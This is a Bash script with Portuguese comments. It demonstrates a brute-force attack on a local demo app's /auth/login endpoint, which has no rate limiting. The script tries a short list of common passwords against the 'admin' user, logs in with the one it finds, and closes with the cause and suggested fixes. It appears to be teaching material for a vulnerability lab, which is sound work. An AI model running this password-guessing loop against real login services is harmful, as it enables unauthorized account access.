#!/usr/bin/env bash
# Demonstração de Ataque de Força Bruta — OWASP A07
# Vulnerabilidade V5: POST /auth/login não tem rate limiting, delay ou lockout
set -euo pipefail

BASE_URL="http://localhost:8001"
ALVO="admin"

sep() { echo -e "\n\033[1;33m─── $* ───\033[0m\n"; }

sep "Ataque de força bruta no usuário '$ALVO'"
echo "O endpoint /auth/login não limita tentativas — qualquer número de requisições é aceito."
echo ""

SENHAS=("password" "12345678" "qwerty" "letmein" "abc123" "123456" "admin123")
ENCONTRADA=""

for senha in "${SENHAS[@]}"; do
  HTTP_CODE=$(curl -s -o /dev/null -w "%{http_code}" \
    -X POST "$BASE_URL/auth/login" \
    -H "Content-Type: application/json" \
    -d "{\"username\": \"$ALVO\", \"password\": \"$senha\"}")

  if [ "$HTTP_CODE" = "200" ]; then
    echo "  ✓ SENHA ENCONTRADA: $senha (tentativa $((${#SENHAS[@]} - ${#SENHAS[@]} + $(echo "${SENHAS[@]}" | tr ' ' '\n' | grep -n "^${senha}$" | cut -d: -f1))))"
    ENCONTRADA="$senha"
    break
  else
    echo "  ✗ Tentativa: $senha → HTTP $HTTP_CODE"
  fi
done

sep "Explorando com a senha encontrada"
if [ -n "$ENCONTRADA" ]; then
  curl -s -X POST "$BASE_URL/auth/login" \
    -H "Content-Type: application/json" \
    -d "{\"username\": \"$ALVO\", \"password\": \"$ENCONTRADA\"}" | python3 -m json.tool
fi

sep "Resultado"
echo "A senha do admin foi descoberta em segundos sem nenhum bloqueio."
echo "Causa:    sem rate limiting, sem lockout, sem CAPTCHA, sem delay progressivo."
echo "Correção: implementar rate limiting (ex: slowapi — 5 tentativas/minuto por IP),"
echo "          lockout temporário após N falhas, e monitoramento de IPs suspeitos."
